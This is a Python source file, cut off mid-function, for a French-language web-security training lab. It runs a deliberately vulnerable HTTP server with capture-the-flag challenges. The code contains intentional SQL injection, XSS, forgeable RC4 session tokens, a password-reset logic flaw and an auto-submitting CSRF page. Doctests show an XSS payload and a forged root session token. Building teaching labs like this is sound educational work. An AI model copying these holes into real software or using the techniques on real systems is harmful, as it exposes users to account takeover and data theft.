#!/usr/bin/env python3
# -*- coding: utf-8 -*-

###################
#    This module implements the vulnerable web app with flags for the lab
#    Copyright (C) 2026  Maurice Lambert

#    This program is free software: you can redistribute it and/or modify
#    it under the terms of the GNU General Public License as published by
#    the Free Software Foundation, either version 3 of the License, or
#    (at your option) any later version.

#    This program is distributed in the hope that it will be useful,
#    but WITHOUT ANY WARRANTY; without even the implied warranty of
#    MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
#    GNU General Public License for more details.

#    You should have received a copy of the GNU General Public License
#    along with this program.  If not, see <https://www.gnu.org/licenses/>.
##################

from urllib.parse import urlparse, parse_qs, unquote
from secrets import token_bytes, compare_digest
from hashlib import pbkdf2_hmac
from collections import Counter
from functools import cache
from http import cookies
from html import escape
import socketserver
import http.server
import sqlite3
import base64
import time
import json
import re

db = sqlite3.connect(":memory:", check_same_thread=False)
cursor = db.cursor()

cursor.execute("""
CREATE TABLE users(
    id INTEGER PRIMARY KEY,
    username TEXT,
    description TEXT,
    password TEXT
)
""")

cursor.executemany(
    "INSERT INTO users(username, description, password) VALUES(?, ?, ?)",
    [
        ("%", "You got the flag, congratulations!", "FLAG{sqlite_injection}"),
        ("alice", "Alice account", "Alice123!"),
        ("bob", "Bob account", "Bob987#"),
        ("charlie", "Charlie account", "Charlie345@"),
        ("root", "Target credentials for /challenge5.3", "3cbbd8ab7cad6f899e2b6697af278f2c9efc8015"),
    ]
)

db.commit()

RC4_KEY = token_bytes(32)
SESSION_DURATION = 3600
PASSWORD_ITERATIONS = 200_000

root_salt = token_bytes(16)
root_password = token_bytes(32)
USERS = {}
USERS["root"] = (root_salt, pbkdf2_hmac("sha256", root_password, root_salt, PASSWORD_ITERATIONS))

def rc4(key: bytes, data: bytes) -> bytes:
    S = list(range(256))
    j = 0
    for i in range(256):
        j = (j + S[i] + key[i % len(key)]) % 256
        S[i], S[j] = S[j], S[i]
    i = j = 0
    output = bytearray()
    for byte in data:
        i = (i + 1) % 256
        j = (j + S[i]) % 256
        S[i], S[j] = S[j], S[i]
        k = S[(S[i] + S[j]) % 256]
        output.append(byte ^ k)
    return bytes(output)

def create_session(username):
    timestamp = int(time.time()).to_bytes(4, "big")
    plaintext = timestamp + username.encode("utf-8")
    encrypted = rc4(RC4_KEY, plaintext)
    return base64.urlsafe_b64encode(encrypted).decode()

def read_session(token):
    try:
        encrypted = base64.urlsafe_b64decode(token)
        plaintext = rc4(RC4_KEY, encrypted)
        if len(plaintext) < 5:
            return None
        timestamp = int.from_bytes(plaintext[:4], "big")
        if time.time() - timestamp > SESSION_DURATION:
            return None
        if timestamp > time.time() + 60:
            return None
        username = plaintext[4:].decode("utf-8")
        if username not in USERS:
            return None
        return username
    except:
        return None

def verify_totp(username, totp):
    return False

def page(title, color, content):
    return f"""<!DOCTYPE html>
<html lang="fr">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1">
    <title>{title} | Web Security Lab</title>
    <style>
        :root {{
            color-scheme: dark;
            --bg: #0b1120;
            --panel: #111c30;
            --border: #263650;
            --text: #e5edf8;
            --muted: #94a3b8;
            --accent: #22d3ee;
        }}

        * {{ box-sizing: border-box; }}

        body {{
            margin: 0;
            min-height: 100vh;
            background:
                radial-gradient(ellipse at 50% 0%,
                    #152945 0%, transparent 60%),
                var(--bg);
            color: var(--text);
            font-family: Inter, system-ui, sans-serif;
            line-height: 1.6;
        }}

        header {{
            border-bottom: 1px solid var(--border);
            padding: 18px 6%;
            display: flex;
            justify-content: space-between;
            align-items: center;
            gap: 20px;
            flex-wrap: wrap;
            background: rgba(11, 17, 32, .85);
        }}

        .brand {{
            color: white;
            font-size: 19px;
            font-weight: 800;
            letter-spacing: 2px;
        }}

        .brand span {{ color: var(--accent); }}

        nav {{
            display: flex;
            flex-wrap: wrap;
            gap: 16px;
        }}

        nav a {{
            color: var(--muted);
            text-decoration: none;
            font-size: 13px;
        }}

        nav a:hover {{ color: var(--accent); }}

        main {{
            width: min(760px, calc(100% - 32px));
            margin: 70px auto;
        }}

        .eyebrow {{
            color: var(--accent);
            font-size: 11px;
            font-weight: 800;
            letter-spacing: 3px;
            text-transform: uppercase;
        }}

        h1 {{
            font-size: clamp(28px, 5vw, 42px);
            line-height: 1.2;
            margin: 12px 0 28px;
            overflow-wrap: anywhere;
        }}

        .content {{
            background: var(--panel);
            border: 1px solid var(--border);
            border-top: 3px solid {color};
            border-radius: 14px;
            padding: clamp(20px, 5vw, 36px);
            box-shadow: 0 20px 60px #00000030;
            overflow-wrap: anywhere;
        }}

        input, textarea, select {{
            max-width: 100%;
            background: #0b1324;
            color: var(--text);
            border: 1px solid var(--border);
            border-radius: 8px;
            padding: 11px 13px;
            font: inherit;
        }}

        input:focus, textarea:focus, select:focus {{
            outline: 2px solid var(--accent);
            outline-offset: 2px;
        }}

        button {{
            background: var(--accent);
            color: #08202a;
            border: 0;
            border-radius: 8px;
            padding: 12px 18px;
            font-weight: 800;
            cursor: pointer;
        }}

        button:hover {{ background: #a5f3fc; }}

        a {{ color: var(--accent); }}

        pre {{
            background: #080e19;
            border: 1px solid var(--border);
            border-radius: 8px;
            padding: 16px;
            overflow-x: auto;
            white-space: pre-wrap;
            overflow-wrap: anywhere;
        }}

        footer {{
            border-top: 1px solid var(--border);
            color: var(--muted);
            padding: 24px;
            text-align: center;
            font-size: 12px;
        }}

        @media (max-width: 600px) {{
            header {{ padding: 16px; }}
            nav {{ gap: 10px; }}
            main {{ margin: 36px auto; }}
        }}
    </style>
</head>
<body>
    <header>
        <div class="brand"><span>◆</span> WEB SECURITY LAB</div>
        <nav>
            <a href="/">Accueil</a>
            <a href="/challenge2">URL</a>
            <a href="/challenge3">HTTP</a>
            <a href="/challenge5">Bruteforce</a>
            <a href="/challenge6">Sessions</a>
            <a href="/challenge7">Injections</a>
            <a href="/challenge10">Dashboard</a>
            <a href="/demo1">Messagerie</a>
            <a href="/proxy-interface">Proxy</a>
        </nav>
    </header>

    <main>
        <div class="eyebrow">Laboratoire pédagogique</div>
        <h1>{title}</h1>
        <section class="content">
            {content}
        </section>
    </main>

    <footer>
        WEB SECURITY LAB · Environnement de test
    </footer>
</body>
</html>"""
    return f"""
<!DOCTYPE html>
<html>
<head>
    <title>{title}</title>
    <style>
        body {{
            background: #111;
            color: {color};
            font-family: monospace;
            text-align: center;
            margin-top: 100px;
        }}
        .flag {{
            font-size: 30px;
            border: 2px solid {color};
            display: inline-block;
            padding: 20px;
            border-radius: 10px;
        }}
    </style>
</head>
<body>
    <h1>{title}</h1>
    <div class="flag">
        {content}
    </div>
</body>
</html>
"""

@cache
def attack_cache(path: str) -> str:
    r"""
    >>> s = socket()
    >>> s.connect(("127.0.0.1", 8080))
    >>> s.sendall(b'GET / HTTP/1.0\r\nHost: <script>alert("abc")</script>\r\n\r\n')
    >>> s.recv(4096)
    b'HTTP/1.0 200 OK\r\nServer: BaseHTTP/0.6 Python/3.14.2\r\nDate: Thu, 03 Sep 2026 18:17:52 GMT\r\nContent-type: text/html; charset=utf-8\r\n\r\n\n<!DOCTYPE html>\n<html>\n<head>\n    <title>404 - Page not found</title>\n    <style>\n        body {\n            background: #111;\n            color: yellow;\n            font-family: monospace;\n            text-align: center;\n            margin-top: 100px;\n        }\n        .flag {\n            font-size: 30px;\n            border: 2px solid yellow;\n            display: inline-block;\n            padding: 20px;\n            border-radius: 10px;\n        }\n    </style>\n</head>\n<body>\n    <h1>404 - Page not found</h1>\n    <div class="flag">\n        Welcome on <script>alert("abc")</script>, \'/\' doesn\'t exist.\n    </div>\n</body>\n</html>\n'
    >>> s.close()
    """

    return page(
        "404 - Page not found",
        "yellow",
        f"Welcome on {HOST}, {path!r} doesn't exist.",
    )

HOST = "localhost"
POST_404_PATH = {}

HTML_CHALLENGE1 = page(
    "Challenge 1",
    "#00ff00",
    "FLAG{server_http_localhost}"
).encode("utf-8")


HTML_CHALLENGE2_OK = page(
    "Challenge 2",
    "#00ff00",
    "FLAG{auth_admin_pass_validee}"
).encode("utf-8")

HTML_CHALLENGE2_FAIL = page(
    "Challenge 2",
    "red",
    "Authentication required"
).encode("utf-8")


HTML_CHALLENGE4_FAIL = page(
    "Challenge 4",
    "red",
    "Forbidden"
).encode("utf-8")

HTML_CHALLENGE5_OK = page(
    "Challenge 5.1",
    "#00ff00",
    """
    <pre><code>FLAG{basic_auth_bruteforce}</code></pre><hr>
    <form method="POST" action="/challenge5.1">
        <label for="username">Username:</label><input name="username" type="text"><br><br>
        <label for="password">Password:</label><input name="password" type="password"><br><br>
        <input type="submit">
    </form>
    """
).encode("utf-8")

HTML_CHALLENGE5_1_OK = page(
    "Challenge 5.2",
    "#00ff00",
    """
    <pre><code>FLAG{bruteforce_credentials}</code></pre><hr>
    <form method="POST" action="/challenge5.2">
        <label for="username">Username:</label><input name="username" type="text"><br><br>
        <label for="password">Password:</label><input name="password" type="password"><br><br>
        <input type="submit">
    </form>
    """
).encode("utf-8")

HTML_CHALLENGE5_2_OK = page(
    "Challenge 5.2",
    "#00ff00",
    "FLAG{bruteforce_timing_attack}"
).encode("utf-8")

HTML_CHALLENGE5_3_OK = page(
    "Challenge 5.3",
    "#00ff00",
    "FLAG{bruteforce_custom_wordlist}"
).encode("utf-8")

HTML_CHALLENGE5_FAIL = page(
    "Challenge 5",
    "red",
    "Authentication required"
).encode("utf-8")

HTML_CHALLENGE5_1_USERNAME_FAIL = page(
    "Challenge 5.1",
    "red",
    "Invalid username"
).encode("utf-8")

HTML_CHALLENGE5_1_PASSWORD_FAIL = page(
    "Challenge 5.1",
    "red",
    "Invalid password"
).encode("utf-8")

HTML_CHALLENGE5_2_FAIL = page(
    "Challenge 5.2",
    "red",
    "Invalid credentials"
).encode("utf-8")

HTML_CHALLENGE5_3_FAIL = page(
    "Challenge 5.3",
    "red",
    "Invalid credentials"
).encode("utf-8")

HTML_CHALLENGE8_REGISTRATION_FAIL = page(
    "Challenge 8",
    "red",
    "Invalid registration"
).encode("utf-8")

HTML_CHALLENGE8_USER_EXISTS = page(
    "Challenge 8",
    "red",
    "Username already exists"
).encode("utf-8")

HTML_CHALLENGE8_ACCOUNT_CREATED = page(
    "Challenge 8",
    "#00ff00",
    "Account successfully created. <a href='/challenge10'>Login</a>"
).encode("utf-8")

HTML_CHALLENGE8_CREDENTIALS_FAIL = page(
    "Challenge 8",
    "red",
    "Invalid credentials"
).encode("utf-8")

HTML_CHALLENGE8_AUTH_REQUIRED = page(
    "Challenge 8",
    "red",
    "Authentication required"
).encode("utf-8")

HTML_CHALLENGE8_SESSION_FAIL = page(
    "Challenge 8",
    "red",
    "Invalid session"
).encode("utf-8")

HTML_CHALLENGE8_AUTH_SUCCESS = page(
    "Challenge 8",
    "#00ff00",
    """<h2>Authentication successful</h2>
        <p>Your session has been created.</p>
        <a href="/challenge10/dashboard">Access dashboard</a>"""
).encode("utf-8")

HTML_CHALLENGE8_AUTH_ROOT = page(
    "Challenge 8",
    "#00ff00",
    """<h2>Root - Full account takeover</h2>
        <pre><code>FLAG{R4C3_CONDITI0N}</code></pre>
        <a href="/challenge10/dashboard">Access dashboard</a>"""
).encode("utf-8")

HTML_CHALLENGE8_FLAG = page(
    "Challenge 8",
    "#00ff00",
    "<h2>Welcome root!</h2><pre><code>FLAG{crypto_weakness}</code></pre>"
).encode("utf-8")

HTML_CHALLENGE8_LOGOUT = page(
    "Challenge 8",
    "#22d3ee",
    "You have been logged out."
).encode("utf-8")

HTML_CHALLENGE8 = page(
    "Challenge 8",
    "#22d3ee",
    """<h3>Register</h3>
    <form action="/challenge10/register" method="POST">
        <input name="username" placeholder="Username" required>
        <input name="password" type="password" placeholder="Password" required>
        <button type="submit">Register</button>
    </form>

    <hr>

    <h3>Login</h3>
    <form action="/challenge10/login" method="POST">
        <input name="username" placeholder="Username" required>
        <input name="password" type="password" placeholder="Password" required>
        <button type="submit">Login</button>
    </form>

    <hr>

    <h3>Reset password</h3>
    <a href="/challenge10/reset">To change your password, click here</a>"""
).encode("utf-8")

HTML_CHALLENGE8_RESET_SUCCESS = page(
    "Challenge 8",
    "#00ff00",
    "Password successfully reset."
).encode("utf-8")

HTML_CHALLENGE8_RESET_FAIL = page(
    "Challenge 8",
    "red",
    "Password reset failed."
).encode("utf-8")

HTML_CHALLENGE8_RESET = page(
    "Challenge 8 - Password Reset",
    "#22d3ee",
    """<h2>Password reset</h2>
        <form action="/challenge10/reset" method="POST">
            <input name="username" type="text" placeholder="username">
            <input name="current_password" type="password" placeholder="Current password">
            <input name="totp" type="text" placeholder="TOTP code"><br><br>
            <input name="new_password" type="password" placeholder="New password" required><br><br>
            <button type="submit">Reset password</button>
        </form>""").encode('utf-8')

HTML_FLAG1 = """<!DOCTYPE html>
<html lang="fr">
    <head>
        <meta charset="UTF-8">
        <meta name="viewport" content="width=device-width, initial-scale=1.0">
        <title>Mini CTF</title>
        <style>
            body {
                margin: 0;
                background: linear-gradient(135deg, #0f172a, #1e293b);
                color: white;
                font-family: Arial, sans-serif;
                display: flex;
                justify-content: center;
                align-items: center;
                height: 100vh;
            }

            .card {
                text-align: center;
                background: rgba(255,255,255,0.08);
                padding: 40px;
                border-radius: 15px;
                backdrop-filter: blur(10px);
                box-shadow: 0 0 20px rgba(0,0,0,.4);
            }

            h1 {
                color: #38bdf8;
            }

            p {
                color: #cbd5e1;
            }

            button {
                margin-top: 20px;
                padding: 10px 25px;
                border: none;
                border-radius: 8px;
                background: #38bdf8;
                color: white;
                cursor: pointer;
                font-size: 16px;
            }

            button:hover {
                background: #0ea5e9;
            }
        </style>
    </head>
    <body>

    <!--
        Félicitations !
        Tu as trouvé le flag.

        FLAG{Inspecter_Le_Code_Source}
    -->

    <div class="card">
        <h1>🔐 Mini CTF</h1>
        <p>Le flag est caché quelque part sur cette page...</p>
        <button onclick="alert('Tu cherches au bon endroit ? 😉')">
            Chercher le flag
        </button>
    </div>

    </body>
</html>""".encode("utf-8")

HTML_HTTP0_9 = page("Old protocol", "#00ff00", "<pre><code>FLAG{0ld_9rotocol}</code></pre>").encode("utf-8")

HTML_PROXY_INTERFACE = page("Client POST du proxy", "#22d3ee", """<style>
            .forms {
                display: grid;
                grid-template-columns: repeat(auto-fit, minmax(260px, 1fr));
                gap: 20px;
            }
            .form-card {
                background: #111c30;
                border: 1px solid #263650;
                border-radius: 14px;
                padding: 24px;
            }
            .form-card h2 {
                font-size: 18px;
                margin-top: 0;
            }
            .form-card p {
                font-size: 13px;
                color: #94a3b8;
            }
            .form-card input {
                width: 100%;
                margin-bottom: 12px;
            }
            .form-card button {
                width: 100%;
            }
            .method {
                color: #22d3ee;
                font-size: 11px;
                letter-spacing: 2px;
                font-weight: bold;
            }
        </style>

        <p>Interface de test des requêtes POST via le proxy HTTP.</p>

        <div class="forms">

            <section class="form-card">
                <span class="method">POST /challenge6/login</span>
                <h2>Connexion</h2>
                <p>Authentification de l'espace membre.</p>
                <form method="POST"
                      action="http://localhost:8000/proxy?path=%2Fchallenge6%2Flogin">
                    <label>Nom d'utilisateur</label>
                    <input name="username" value="admin" required>

                    <label>Mot de passe</label>
                    <input name="password" type="password"
                           placeholder="Mot de passe" required>

                    <button type="submit">Se connecter</button>
                </form>
            </section>

            <section class="form-card">
                <span class="method">POST /challenge7</span>
                <h2>Recherche utilisateur</h2>
                <p>Rechercher un compte dans l'annuaire.</p>
                <form method="POST"
                      action="http://localhost:8000/proxy?path=%2Fchallenge7">
                    <label>Nom à rechercher</label>
                    <input name="name" value="alice" required>

                    <button type="submit">Rechercher</button>
                </form>
            </section>

            <section class="form-card">
                <span class="method">POST /demo1/login</span>
                <h2>Connexion messagerie</h2>
                <p>Accéder à la messagerie interne.</p>
                <form method="POST"
                      action="http://localhost:8000/proxy?path=%2Fdemo1%2Flogin">
                    <label>Nom d'utilisateur</label>
                    <input name="username" value="student" required>

                    <button type="submit">Entrer</button>
                </form>
            </section>

            <section class="form-card">
                <span class="method">POST /demo1/send</span>
                <h2>Envoyer un message</h2>
                <p>Publier un message dans la messagerie.</p>
                <form method="POST"
                      action="http://localhost:8000/proxy?path=%2Fdemo1%2Fsend">
                    <label>Message</label>
                    <input name="message" placeholder="Votre message" required>

                    <button type="submit">Envoyer le message</button>
                </form>
            </section>

        </div>""").encode("utf-8")

HTML_MESSAGES = page(
    "Messagerie interne",
    "#a78bfa",
    """<p>Identifiez-vous pour accéder à la messagerie.</p>

    <form method="POST" action="/demo1/login">
        <label for="username">Nom d'utilisateur</label><br>
        <input id="username" name="username"
               placeholder="Votre nom" required>
        <br><br>

        <button type="submit">Accéder à la messagerie →</button>
    </form>""").encode("utf-8")

HTML_CHALLENGE3 = page("Challenge 3", "#00ff00", "Look at the HTTP data").encode("utf-8")

HTML_CHALLENGE4_FLAG = page("Challenge 4", "#00ff00", "FLAG{custom_http_method}").encode("utf-8")

HTML_CHALLENGE5_LOGIN = page(
            "Login page", "#22d3ee", """<form method="POST" action="/challenge5.3">
        <label for="username">Username:</label><input name="username" type="text"><br><br>
        <label for="password">Password:</label><input name="password" type="password"><br><br>
        <input type="submit">
    </form>""").encode("utf-8")

HTML_CHALLENGE6 = page(
            "Espace membre",
            "#22d3ee",
            """<p>Connectez-vous pour accéder à votre espace personnel.</p>

            <form method="POST" action="/challenge6/login">
                <label for="username">Nom d'utilisateur</label><br>
                <input id="username" name="username"
                       placeholder="Votre identifiant" required>
                <br><br>

                <label for="password">Mot de passe</label><br>
                <input id="password" name="password" type="password"
                       placeholder="Votre mot de passe" required>
                <br><br>

                <button type="submit">Se connecter →</button>
            </form>""").encode("utf-8")

HTML_CSRF_CACHE_DECEPTION = """<!DOCTYPE html>
<html>
    <head>
        <meta charset="utf-8">
        <meta name="viewport" content="width=device-width, initial-scale=1">
        <title></title>
    </head>
    <body>
        <form action="http://127.0.0.1:8080/" method="POST">
            <input type="submit" id="exploit">
        </form>
        <script>
            document.getElementById("exploit").click();
        </script>
    </body>
</html>""".encode("utf-8")

references = {
    "9": "FLAG{IDOR_simulation}"
}

messages = [
    ("admin", "Bienvenue sur la messagerie interne.")
]

sessions = {}


class Handler(http.server.BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"
    reset_counter = Counter()

    def end_headers(self):
        if self.content_length is not None:
            self.send_header("Content-Length", str(self.content_length))
            if self.headers.get("Connection") == "keep-alive":
                self.send_header("Connection", "keep-alive")
        super().end_headers()

    def send_html(self, html):
        if isinstance(html, str):
            html = html.encode("utf-8")
        self.content_length = len(html)

        self.send_response(200)
        self.send_header("Content-type", "text/html; charset=utf-8")
        self.end_headers()
        self.wfile.write(html)

    def challenge1(self):
        self.send_html(HTML_CHALLENGE1)

    def challenge2(self):
        parsed = urlparse(self.path)
        if "admin:pass" in parsed.query:
            self.send_html(HTML_CHALLENGE2_OK)
        else:
            self.send_html(HTML_CHALLENGE2_FAIL)

    def challenge3(self):
        self.content_length = len(HTML_CHALLENGE3)
        self.send_response(200)
        self.send_header("Content-type", "text/html; charset=utf-8")
        self.send_header("X-Flag", "FLAG{hidden_in_http_headers}")
        self.end_headers()
        self.wfile.write(HTML_CHALLENGE3)

    def challenge4(self):
        host = self.headers.get("Host")
        if host == "flag.local":
            self.send_html(HTML_CHALLENGE4_FLAG)
        else:
            self.send_html(HTML_CHALLENGE4_FAIL)

    def challenge5(self):
        auth = self.headers.get("Authorization")
        expected = "Basic " + base64.b64encode(b"admin:love4ever").decode()
        if auth == expected:
            self.send_html(HTML_CHALLENGE5_OK)
        else:
            self.content_length = len(HTML_CHALLENGE5_FAIL)
            self.send_response(401)
            self.send_header("WWW-Authenticate", 'Basic realm="Challenge5"')
            self.send_header("Content-type", "text/html; charset=utf-8")
            self.end_headers()
            self.wfile.write(HTML_CHALLENGE5_FAIL)

    def challenge5_1_post(self):
        length = int(self.headers.get("Content-Length", 0))
        data = parse_qs(self.rfile.read(length).decode("utf-8"))
        username = data.get("username", [""])[0]
        password = data.get("password", [""])[0]
        if username != "marie":
            self.send_html(HTML_CHALLENGE5_1_USERNAME_FAIL)
        elif password != "loveforever":
            self.send_html(HTML_CHALLENGE5_1_PASSWORD_FAIL)
        else:
            self.send_html(HTML_CHALLENGE5_1_OK)

    def challenge5_2_post(self):
        length = int(self.headers.get("Content-Length", 0))
        data = parse_qs(self.rfile.read(length).decode("utf-8"))
        username = data.get("username", [""])[0]
        if username != "stephan":
            self.send_html(HTML_CHALLENGE5_2_FAIL)
            return
        password = data.get("password", [""])[0]
        if pbkdf2_hmac("sha256", password.encode(), b'SuperS4lT', 1000000).hex() != "1ef641365a2a8e083e1d4e77dc29ba1e1f8be075a42ffb06e3665312f9bef3df":
            self.send_html(HTML_CHALLENGE5_2_FAIL)
            return
        self.send_html(HTML_CHALLENGE5_2_OK)

    def challenge5_3_post(self):
        length = int(self.headers.get("Content-Length", 0))
        data = parse_qs(self.rfile.read(length).decode("utf-8"))
        username = data.get("username", [""])[0]
        password = data.get("password", [""])[0]
        if username != "root" or password != "Root765~":
            self.send_html(HTML_CHALLENGE5_3_FAIL)
        else:
            self.send_html(HTML_CHALLENGE5_3_OK)

    def challenge6_login(self):
        length = int(self.headers.get("Content-Length", 0))
        body = self.rfile.read(length).decode()

        params = dict(
            item.split("=", 1)
            for item in body.split("&")
            if "=" in item
        )

        if (
            params.get("username") == "admin"
            and params.get("password") == "pass"
        ):
            session = {
                "id": 1,
                "username": "admin"
            }

            cookie = base64.b64encode(
                json.dumps(session).encode()
            ).decode()

            self.send_response(302)
            self.send_header("Location", "/challenge6/home")
            self.send_header(
                "Set-Cookie",
                f"session={cookie}; Path=/"
            )
            self.content_length = 0
            self.end_headers()

        else:
            self.content_length = 0
            self.send_response(403)
            self.end_headers()

#         self.send_html(b"""
# <h1>Challenge 6</h1>

# <form method="POST" action="/challenge6/login">
#     <input name="username" placeholder="username"><br><br>
#     <input type="password" name="password" placeholder="password"><br><br>
#     <button>Login</button>
# </form>""")

    def challenge6_home(self):
        username = "guest"
        cookie = cookies.SimpleCookie(self.headers.get("Cookie"))

        if "session" in cookie:
            try:
                session = json.loads(
                    base64.b64decode(
                        cookie["session"].value
                    )
                )
                username = session.get("username", "guest")
            except Exception:
                pass

        html = f"<h1>Welcome {username}</h1>"
        if "<script>" in html.lower():
            html += "<hr><b>FLAG{xss_cookie_tampering}</b>"
        html += "<p><a href='/'>Retour à l'accueil</a></p>"
        self.send_html(page("Mon espace", "#22d3ee", html))

    def challenge7_post(self):
        length = int(self.headers.get("Content-Length", 0))
        body = self.rfile.read(length).decode()
        params = parse_qs(body)

        name = params.get("name", [""])[0]
        if re.match(r"\w", name) is None:
            return self.challenge7("<h2>Invalid filter</h2>")

        query = (
            "SELECT * FROM users WHERE username LIKE"
            f" '%{name}%';"
        )

        output = "<h2>Generated query</h2>"
        output += f"<pre>{query}</pre>"

        try:
            rows = cursor.execute(query).fetchall()
            output += "<h2>Result</h2><pre>"
            if rows:
                for row in rows:
                    output += str(row) + "\n"
            else:
                output += "No result"
            output += "</pre>"
        except Exception as e:
            output += "<h2>SQLite error</h2>"
            output += f"<pre>{e}</pre>"

        self.challenge7(output)

    def challenge7(self, output=""):
        html = f"""<p>Recherchez un utilisateur dans l'annuaire interne.</p>

        <form method="POST" action="/challenge7">
            <label for="name">Nom à rechercher</label><br>
            <input id="name" name="name" value="alice"
                   placeholder="Rechercher un utilisateur" required>
            <button type="submit">Rechercher</button>
        </form>

        <hr style="border-color:#263650;margin:28px 0">

        {output}"""

        self.send_html(page("Annuaire interne", "#22d3ee", html))
        # html = f"""
        # <html>
        # <body style="font-family: monospace">

        # <h1>Challenge 7 - SQL Injection</h1>

        # <form method="POST" action="/challenge7">
        #     Search user :
        #     <input name="name" value="alice">
        #     <button>Search</button>
        # </form>

        # <hr>

        # {output}

        # </body>
        # </html>
        # """

        # self.send_html(html)

    def challenge8_register(self):
        length = int(self.headers.get("Content-Length", 0))
        data = parse_qs(self.rfile.read(length).decode("utf-8"))
        username = data.get("username", [""])[0]
        password = data.get("password", [""])[0]
        if not username or not password:
            self.send_html(HTML_CHALLENGE8_REGISTRATION_FAIL)
            return
        if username in USERS:
            self.send_html(HTML_CHALLENGE8_USER_EXISTS)
            return
        salt = token_bytes(16)
        password_hash = pbkdf2_hmac("sha256", password.encode(), salt, PASSWORD_ITERATIONS)
        USERS[username] = (salt, password_hash)
        self.send_html(HTML_CHALLENGE8_ACCOUNT_CREATED)

    def challenge8_login(self):
        length = int(self.headers.get("Content-Length", 0))
        data = parse_qs(self.rfile.read(length).decode("utf-8"))
        username = data.get("username", [""])[0]
        password = data.get("password", [""])[0]
        account = USERS.get(username)
        if account is None:
            self.send_html(HTML_CHALLENGE8_CREDENTIALS_FAIL)
            return
        salt, expected_hash = account
        password_hash = pbkdf2_hmac("sha256", password.encode(), salt, PASSWORD_ITERATIONS)
        if not compare_digest(password_hash, expected_hash):
            self.send_html(HTML_CHALLENGE8_CREDENTIALS_FAIL)
            return
        cookie = create_session(username)
        self.send_response(200)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.send_header("Set-Cookie", f"session={cookie}; HttpOnly; SameSite=Lax; Path=/")
        self.content_length = len(HTML_CHALLENGE8_AUTH_ROOT if username == "root" else HTML_CHALLENGE8_AUTH_SUCCESS)
        self.end_headers()
        self.wfile.write(HTML_CHALLENGE8_AUTH_ROOT if username == "root" else HTML_CHALLENGE8_AUTH_SUCCESS)

    def challenge8_dashboard(self):
        cookies = http.cookies.SimpleCookie()
        cookies.load(self.headers.get("Cookie", ""))
        if "session" not in cookies:
            self.send_html(HTML_CHALLENGE8_AUTH_REQUIRED)
            return
        username = read_session(cookies["session"].value)
        if username is None:
            self.send_html(HTML_CHALLENGE8_SESSION_FAIL)
            return
        if username == "root":
            self.send_html(HTML_CHALLENGE8_FLAG)
            return
        content = f"""<h2>Welcome {escape(username)}!</h2>
        <p>You are authenticated as a regular user.</p><a href="/challenge10/logout">Logout</a>"""
        self.send_html(page("Challenge 8", "#22d3ee", content))

        r"""
        >>> from base64 import b64decode
        >>> b64decode(b'ObrRBck3z8I=')  # test session1
        b'9\xba\xd1\x05\xc97\xcf\xc2'
        >>> b64decode(b'ObrRUck3z8I=')  # test session2
        b'9\xba\xd1Q\xc97\xcf\xc2'
        >>> b64decode(b'ObrOmMk3z8KY8CuORW95IwAUqhsg') # testtestestestest session3
        b'9\xba\xce\x98\xc97\xcf\xc2\x98\xf0+\x8eEoy#\x00\x14\xaa\x1b '
        >>> [x ^ b'test'[i] for i, x in enumerate(b'\xc97\xcf\xc2')]
        [189, 82, 188, 182]
        >>> [x ^ _[i] for i, x in enumerate(b'root')]
        [207, 61, 211, 194]
        >>> bytes(_)
        b'\xcf=\xd3\xc2'
        >>> b'9\xba\xd1Q\xcf=\xd3\xc2'
        b'9\xba\xd1Q\xcf=\xd3\xc2'
        >>> from base64 import b64encode
        >>> b64encode(_)
        b'ObrRUc8908I='
        >>>
        """

    def challenge8_logout(self):
        self.send_response(200)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.send_header("Set-Cookie", "session=; HttpOnly; SameSite=Lax; Path=/; Max-Age=0")
        self.content_length = len(HTML_CHALLENGE8_LOGOUT)
        self.end_headers()
        self.wfile.write(HTML_CHALLENGE8_LOGOUT)

    def challenge8_reset_password(self):
        cookies = http.cookies.SimpleCookie()
        cookies.load(self.headers.get("Cookie", ""))
        length = int(self.headers.get("Content-Length", 0))
        data = parse_qs(self.rfile.read(length).decode("utf-8"))
        username = data.get("username", [""])[0]
        current_password = data.get("current_password", [""])[0]
        totp = data.get("totp", [""])[0]
        new_password = data.get("new_password", [""])[0]
        if "session" in cookies:
            session_username = read_session(cookies["session"].value)
            if session_username is not None:
                account = USERS.get(session_username)
                if account is not None and username == session_username:
                    self.reset_counter[username] += 1
        account = USERS.get(username)
        if account is None:
            self.send_html(HTML_CHALLENGE8_RESET_FAIL)
            return
        salt, expected_hash = account
        if current_password:
            password_hash = pbkdf2_hmac("sha256", current_password.encode(), salt, PASSWORD_ITERATIONS)
            if compare_digest(password_hash, expected_hash):
                self.reset_counter[username] += 1
        if totp and verify_totp(username, totp):
            self.reset_counter[username] += 1
        if new_password and self.reset_counter[username] >= 2:
            new_salt = token_bytes(16)
            new_hash = pbkdf2_hmac("sha256", new_password.encode(), new_salt, PASSWORD_ITERATIONS)
            USERS[username] = (new_salt, new_hash)
            self.send_html(HTML_CHALLENGE8_RESET_SUCCESS)
        else:
            self.send_html(HTML_CHALLENGE8_RESET_FAIL)
        self.reset_counter[username] = 0

    def demo1(self):
        self.send_html(HTML_MESSAGES)
    #     self.send_html("""
    # <html>
    # <body style="font-family: monospace">

    # <h1>Démonstration 1 - CSRF</h1>

    # <form method="POST" action="/demo1/login">
    #     Nom utilisateur :
    #     <input name="username">
    #     <button>Entrer</button>
    # </form>

    # </body>
    # </html>""")

    def demo1_login(self):
        length = int(self.headers.get("Content-Length",0))
        body = self.rfile.read(length).decode()
        params = parse_qs(body)
        username = params.get("username", ["guest"])[0]
        cookie = base64.b64encode(username.encode()).decode()

        self.content_length = 0
        self.send_response(302)
        self.send_header("Location", "/demo1/messages")
        self.send_header("Set-Cookie", f"user={cookie}; Path=/")
        self.end_headers()

    def get_user(self):
        cookie = cookies.SimpleCookie(self.headers.get("Cookie"))
        if "user" in cookie:
            try:
                return base64.b64decode(cookie["user"].value).decode()
            except:
                pass
        return "anonymous"

    def demo1_messages(self):
        user = self.get_user()
        content = """
    <h1>Messages</h1>

    <h2>Historique</h2>
    <ul>
    """

        for author,msg in messages:
            content += (
                f"<li><b>{author}</b> : {msg}</li>"
            )

        content += f"""
    </ul>

    <h2>Envoyer un message</h2>

    <form method="POST" action="/demo1/send">
    <input name="message">
    <button>Send</button>
    </form>

    <hr>
